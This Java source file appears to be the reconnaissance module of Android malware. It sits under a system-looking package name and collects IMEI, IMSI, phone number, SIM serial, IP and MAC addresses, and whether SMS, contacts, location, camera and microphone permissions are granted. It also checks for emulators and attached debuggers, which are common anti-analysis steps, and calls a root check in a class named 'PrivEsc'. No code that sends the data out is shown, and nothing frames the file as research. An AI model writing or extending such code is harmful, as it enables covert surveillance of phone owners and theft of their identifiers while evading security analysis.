package com.system.deviceinfo;

import android.Manifest;
import android.content.Context;
import android.content.pm.PackageManager;
import android.net.wifi.WifiManager;
import android.os.Build;
import android.telephony.TelephonyManager;
import android.util.DisplayMetrics;
import android.view.WindowManager;
import org.json.JSONArray;
import org.json.JSONObject;
import java.net.InetAddress;
import java.net.NetworkInterface;
import java.util.Enumeration;

public class DeviceInfo {

    public static JSONObject collect(Context ctx) {
        JSONObject info = new JSONObject();
        try {
            // 基本信息
            info.put("model", Build.MODEL);
            info.put("brand", Build.BRAND);
            info.put("manufacturer", Build.MANUFACTURER);
            info.put("android_version", Build.VERSION.RELEASE);
            info.put("sdk_int", Build.VERSION.SDK_INT);
            info.put("build_id", Build.ID);
            info.put("fingerprint", Build.FINGERPRINT);
            info.put("hardware", Build.HARDWARE);
            info.put("device", Build.DEVICE);
            info.put("product", Build.PRODUCT);
            info.put("board", Build.BOARD);
            info.put("host", Build.HOST);
            info.put("tags", Build.TAGS);
            info.put("type", Build.TYPE);
            info.put("user", Build.USER);
            info.put("time", Build.TIME);

            // 电话信息
            TelephonyManager tm = (TelephonyManager) ctx.getSystemService(Context.TELEPHONY_SERVICE);
            if (tm != null) {
                try {
                    info.put("imei", tm.getDeviceId());
                    info.put("imsi", tm.getSubscriberId());
                    info.put("phone_number", tm.getLine1Number());
                    info.put("sim_serial", tm.getSimSerialNumber());
                    info.put("operator", tm.getNetworkOperatorName());
                    info.put("sim_operator", tm.getSimOperatorName());
                    info.put("network_type", tm.getNetworkType());
                    info.put("phone_type", tm.getPhoneType());
                } catch (SecurityException e) {
                    info.put("telephony_error", e.getMessage());
                }
            }

            // 网络信息
            info.put("ip_address", getIPAddress());
            info.put("mac_address", getMacAddress(ctx));

            // 屏幕信息
            WindowManager wm = (WindowManager) ctx.getSystemService(Context.WINDOW_SERVICE);
            DisplayMetrics dm = new DisplayMetrics();
            wm.getDefaultDisplay().getMetrics(dm);
            info.put("screen_width", dm.widthPixels);
            info.put("screen_height", dm.heightPixels);
            info.put("screen_density", dm.density);

            // 权限状态
            JSONArray perms = new JSONArray();
            String[] permList = {
                Manifest.permission.READ_SMS,
                Manifest.permission.READ_CONTACTS,
                Manifest.permission.ACCESS_FINE_LOCATION,
                Manifest.permission.CAMERA,
                Manifest.permission.RECORD_AUDIO
            };
            for (String perm : permList) {
                boolean granted = ctx.checkSelfPermission(perm) == PackageManager.PERMISSION_GRANTED;
                perms.put(new JSONObject().put("name", perm).put("granted", granted));
            }
            info.put("permissions", perms);

            // Root状态
            info.put("is_rooted", PrivEsc.checkRoot());
            info.put("is_emulator", isEmulator());
            info.put("is_debug", isDebuggerAttached());

        } catch (Exception e) {
            try { info.put("error", e.getMessage()); } catch (Exception ex) {}
        }
        return info;
    }

    private static String getIPAddress() {
        try {
            for (Enumeration<NetworkInterface> en = NetworkInterface.getNetworkInterfaces(); en.hasMoreElements();) {
                NetworkInterface intf = en.nextElement();
                for (Enumeration<InetAddress> enumIpAddr = intf.getInetAddresses(); enumIpAddr.hasMoreElements();) {
                    InetAddress inetAddress = enumIpAddr.nextElement();
                    if (!inetAddress.isLoopbackAddress() && inetAddress.getAddress().length == 4) {
                        return inetAddress.getHostAddress();
                    }
                }
            }
        } catch (Exception e) {}
        return "unknown";
    }

    private static String getMacAddress(Context ctx) {
        try {
            WifiManager wm = (WifiManager) ctx.getSystemService(Context.WIFI_SERVICE);
            return wm.getConnectionInfo().getMacAddress();
        } catch (Exception e) {}
        return "unknown";
    }

    public static boolean isEmulator() {
        return Build.FINGERPRINT.startsWith("generic")
                || Build.FINGERPRINT.startsWith("unknown")
                || Build.MODEL.contains("google_sdk")
                || Build.MODEL.contains("Emulator")
                || Build.MODEL.contains("Android SDK built for x86")
                || Build.MANUFACTURER.contains("Genymotion")
                || Build.BRAND.startsWith("generic")
                || Build.DEVICE.startsWith("generic");
    }

    public static boolean isDebuggerAttached() {
        return android.os.Debug.isDebuggerConnected() || android.os.Debug.waitingForDebugger();
    }
}
